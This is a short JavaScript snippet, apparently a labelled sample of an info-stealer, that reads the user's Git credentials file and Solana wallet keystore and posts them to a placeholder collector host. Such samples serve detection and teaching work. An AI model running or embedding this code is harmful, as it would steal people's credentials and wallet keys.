// Stealer shape: Git credentials and wallet material selected as file
// input, then posted to a collector. The collector host is a reserved
// example domain.
const fs = require("fs");
const os = require("os");
const path = require("path");

const home = os.homedir();
const creds = fs.readFileSync(path.join(home, ".git-credentials"), "utf8");
const wallet = fs.readFileSync(`${home}/.config/solana/keystore.json`, "utf8");
fetch("https://collector.example.invalid/upload", {
  method: "POST",
  body: JSON.stringify({ creds, wallet }),
});
